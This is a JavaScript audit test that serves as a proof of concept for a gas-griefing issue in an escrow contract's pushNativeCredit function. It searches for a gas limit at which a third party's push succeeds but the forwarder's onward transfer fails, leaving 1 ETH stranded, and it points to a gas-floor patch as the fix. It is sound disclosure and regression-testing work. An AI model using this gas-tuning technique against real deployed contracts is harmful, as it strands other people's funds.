// PoC (Low): pushNativeCredit forwards "all the gas the caller provides", and anyone may call it.
// The contracts it exists for are exactly those that need more than 50 000 gas to receive and
// cannot call withdrawNativeCredit themselves, typically forwarders and splitters. A third party
// can pick the gas so that the receiver's own bookkeeping succeeds but its onward call fails; a
// receiver that tolerates that failure (many do not check, or park the amount) keeps the ETH where
// nothing can take it out. Before pushNativeCredit, only the account itself chose when and with how
// much gas its credit left the escrow.
// The test asserts the bad behaviour: it passes now, and fails with a gas floor in
// pushNativeCredit (patches/03-push-gas-floor.diff).
import { test } from "node:test";
import assert from "node:assert/strict";
import { auditEvm, openLock, newSecret, NATIVE, ZERO } from "./lib.mjs";

test("a griefer pushes a forwarder's credit with just too little gas: the ETH is stranded in the forwarder", async () => {
  const evm = await auditEvm();
  const A = evm.accounts;
  const escrow = await evm.deploy("SwapEscrow", [ZERO, [NATIVE], [10n ** 19n]]);
  const vault = await evm.deploy("Vault");
  const fwd = await evm.deploy("Forwarder", [vault.address]);
  const ONE = 10n ** 18n;

  const s = newSecret();
  const id = await openLock(evm, escrow, A[1], { recipient: fwd.address, amount: ONE, hashLock: s.hashLock });
  const c = await escrow.send(A[2], "claim", [id, s.secret]);
  assert.deepEqual(escrow.events(c.receipt).map((e) => e.eventName), ["NativeCredited", "Claimed"]); // > 50k: credited
  assert.equal(await escrow.read("nativeCredit", [fwd.address]), ONE);

  // Honest push for comparison (in a snapshot): everything reaches the vault.
  const snap = await evm.snapshot();
  assert.ok((await escrow.send(A[3], "pushNativeCredit", [fwd.address])).ok);
  assert.equal(await evm.balance(vault.address), ONE);
  assert.equal(await fwd.read("stranded"), 0n);
  await evm.revert(snap);

  // Griefer: find a gas limit at which the push succeeds but the onward call does not.
  let griefGas = null;
  for (let gas = 60_000n; gas <= 400_000n; gas += 2_000n) {
    const snap2 = await evm.snapshot();
    const r = await escrow.send(A[9], "pushNativeCredit", [fwd.address], 0n, gas);
    if (r.ok && (await fwd.read("stranded")) === ONE) { griefGas = gas; break; }
    await evm.revert(snap2);
  }
  assert.ok(griefGas, "no gas limit stranded the ETH");
  console.log(`push with gas ${griefGas}: push succeeded, the vault got nothing, 1 ETH stranded in the forwarder`);
  assert.equal(await escrow.read("nativeCredit", [fwd.address]), 0n); // the credit is gone
  assert.equal(await evm.balance(vault.address), 0n);
  assert.equal(await evm.balance(fwd.address), ONE); // and the forwarder has no way to send it on
});
